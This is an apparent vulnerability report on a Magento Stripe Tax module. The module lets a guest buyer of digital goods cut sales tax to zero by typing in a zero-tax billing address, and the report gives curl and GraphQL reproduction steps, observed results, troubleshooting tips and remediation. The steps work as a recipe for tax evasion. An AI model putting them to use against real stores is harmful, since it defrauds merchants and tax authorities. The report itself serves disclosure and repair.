# Digital-goods tax underpayment via attacker-asserted billing destination (no IP/card-country corroboration)

| | |
|---|---|
| **Severity** | Low / Medium |
| **CVSS 3.1** | 5.3 — `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N` (financial integrity; per-order, low value) |
| **Component** | `StripeIntegration_Tax` v1.2.3 (Stripe Tax module) |
| **Endpoint** | GraphQL cart / storefront checkout (billing address) |
| **Auth required** | None (guest checkout) |
| **Attacker prerequisite** | Store has Stripe Tax enabled and sells a taxable virtual/digital product |
| **Status** | Reproduced live (impact) |

## Summary

For virtual/digital goods, the Stripe Tax module computes sales tax **entirely from the
client-supplied billing address**. There is no shipment to corroborate the destination
(virtual good), and the module performs **no cross-check against the card country or the
buyer's IP**. A remote buyer simply declares a zero-tax destination (e.g. Oregon, or a
foreign unregistered country) and the tax drops to `$0`, with no friction and no other change
to the cart.

## Affected code

- `StripeIntegration/Tax/Helper/CustomerDetails.php:80-102` — place-of-supply is taken from
  the client-entered address.
- `StripeIntegration/Tax/.../Request/CustomerDetails.php:27-41` — falls back to IP **only when
  no address resolves**; with an address present, no IP/card-country corroboration occurs.

## Steps to reproduce (network only)

> **The bug is *relative*.** It is only visible as a **delta**: a *registered* destination must
> be taxed and a *0%-tax* destination must not. If both come back `$0` there is no delta to see —
> that means a precondition is missing (most often: no active tax registration, or the module is
> failing open). Verify the baseline (CA) is actually taxed **first**, then compare.

### Preconditions (verify all four)

1. **Stripe account has Stripe Tax active**, with an **origin** and **≥1 registration** (CA
   below). With no registration Stripe returns `$0` for *every* address.
2. **Stripe Tax module enabled** with valid keys — otherwise every calc fails open to `$0`
   (`Model/StripeTax.php` zero-tax fallback) and the baseline also shows `$0`.
3. A **truly virtual** SKU in a **taxable** tax class mapped to a Stripe tax code. A
   non-taxable class ⇒ `$0` everywhere.
4. You change the **billing** address (a virtual cart collects no shipping address, so billing
   is the place-of-supply) and re-read `applied_taxes`. Always include a **postcode** — a US
   address with no postcode deliberately falls through to the IP path
   (`Helper/CustomerDetails.php:85`).

### A. Stripe account — origin + CA registration

```bash
SK=sk_test_...   # Stripe Tax test secret key

curl -s -X POST https://api.stripe.com/v1/tax/settings -u "$SK:" \
  -d 'head_office[address][line1]=1 Market St' -d 'head_office[address][city]=San Francisco' \
  -d 'head_office[address][state]=CA' -d 'head_office[address][postal_code]=94105' \
  -d 'head_office[address][country]=US' -d 'defaults[tax_behavior]=exclusive' -d 'defaults[tax_code]=txcd_99999999'

curl -s -X POST https://api.stripe.com/v1/tax/registrations -u "$SK:" \
  -d country=US -d 'country_options[us][state]=CA' -d 'country_options[us][type]=state_sales_tax' -d active_from=now

# CONFIRM a registration is active (the #1 repro killer):
curl -s https://api.stripe.com/v1/tax/registrations -u "$SK:" \
  | python3 -c 'import sys,json;[print(r["country"],r.get("country_options"),r["status"]) for r in json.load(sys.stdin)["data"]]'
# EXPECT: at least one  ... active
```

### B. Magento — enable module + virtual SKU

```bash
docker exec -u www-data magento-phpfpm-1 sh -c 'cd /var/www/html && \
  php bin/magento config:set tax/stripe_tax/enabled 1 && \
  php bin/magento config:set tax/stripe_tax/stripe_mode test && \
  php bin/magento config:set tax/stripe_tax/stripe_test_pk pk_test_... && \
  php bin/magento config:set tax/stripe_tax/stripe_test_sk sk_test_... && php bin/magento cache:flush'
# virtual SKU VIRTUAL-POC @ $100, Taxable Goods class:
docker exec -u www-data magento-phpfpm-1 sh -c 'cd /var/www/html && php -f /tmp/stripe-poc/repro/make_virtual.php'
```

### C. One cart, change only the billing destination

```bash
GQL(){ curl -sk https://magento.test/graphql -H 'Content-Type: application/json' --data "$1"; }
CART=$(GQL '{"query":"mutation{createEmptyCart}"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["createEmptyCart"])')
GQL "{\"query\":\"mutation{addProductsToCart(cartId:\\\"$CART\\\",cartItems:[{quantity:1,sku:\\\"VIRTUAL-POC\\\"}]){cart{items{quantity}} user_errors{message}}}\"}"
GQL "{\"query\":\"mutation{setGuestEmailOnCart(input:{cart_id:\\\"$CART\\\",email:\\\"s@example.com\\\"}){cart{email}}}\"}" >/dev/null

# A) Honest, REGISTERED destination — MUST show tax:
GQL "{\"query\":\"mutation{setBillingAddressOnCart(input:{cart_id:\\\"$CART\\\",billing_address:{address:{firstname:T,lastname:T,street:[\\\"1 Market St\\\"],city:\\\"San Francisco\\\",region:CA,postcode:\\\"94105\\\",country_code:US,telephone:\\\"3105550000\\\"}}}){cart{prices{grand_total{value} applied_taxes{label amount{value}}}}}}\"}"

# B) Declared 0%-tax destination — same cart, only address changed:
GQL "{\"query\":\"mutation{setBillingAddressOnCart(input:{cart_id:\\\"$CART\\\",billing_address:{address:{firstname:T,lastname:T,street:[\\\"1 SW Main St\\\"],city:Portland,region:OR,postcode:\\\"97204\\\",country_code:US,telephone:\\\"3105550000\\\"}}}){cart{prices{grand_total{value} applied_taxes{label amount{value}}}}}}\"}"
```

**Observed (same item, same shopper, only destination changed):**

| Asserted destination | `applied_taxes` | `grand_total` |
|---|---|---|
| San Francisco, **CA** (registered) | California + SF + BART + … = **$8.63** | 108.63 |
| Portland, **OR** (0% sales tax) | **[] ($0)** | 100.00 |
| Dubai, **AE** (foreign, unregistered) | **[] ($0)** | 100.00 |

No card and no IP involved — only the typed destination changed. Full GraphQL transcript:
[../SecurityAnalysis/VerificationResults/01-REPRODUCTION-STEPS.md](../SecurityAnalysis/VerificationResults/01-REPRODUCTION-STEPS.md) (C5 section).

### If it doesn't reproduce — diagnosis

| What you see | Cause | Fix |
|---|---|---|
| **Both A and B = $0** | No active registration, module failing open (bad keys), or product not taxable | Re-run the registration confirm in A; `tail -f var/log/stripe_tax.log` during call A — an API/zero-tax error means keys/registration; silence + $0 means the SKU isn't taxable |
| **Both A and B taxed** | Address didn't take, or a nexus-everywhere registration | Use a state you are **not** registered in for B (Oregon has no sales tax); confirm you only registered CA |
| **CA (A) shows $0** | CA registration missing/inactive, or CA sent **without postcode** (→ IP path) | Confirm registration `active`; always include `postcode` |
| **No change A→B** | You changed **shipping** not **billing**, or the SKU isn't virtual | Virtual cart ⇒ billing drives tax. Confirm `getIsVirtual()` is true; a physical SKU needs `setShippingAddressesOnCart` |
| **Stale/identical numbers** | 1h request cache hit (`Model/StripeTax/Request/Cache.php`) | Start a fresh `createEmptyCart`, or `php bin/magento cache:flush` between A and B |

## Impact

A buyer physically in a taxed jurisdiction evades sales tax on digital goods by declaring a
0%-tax address. Per-transaction value is low, but it is systematic, frictionless, and
unauditable from the order record (the order legitimately shows the declared address).
This is merchant/tax-authority financial-integrity exposure, not buyer-vs-buyer.

## Remediation

For virtual/digital goods, derive or corroborate the place-of-supply from the **card country
and/or buyer IP**, not solely the typed billing address. At minimum, flag orders where the
declared tax destination diverges from the card country / IP geolocation for digital line
items. (Note: the broader "tax fails open to $0 on any exception" claim from the white-box
pass was *refuted* in verification; this report is scoped strictly to the destination-choice
underpayment, which was reproduced.)
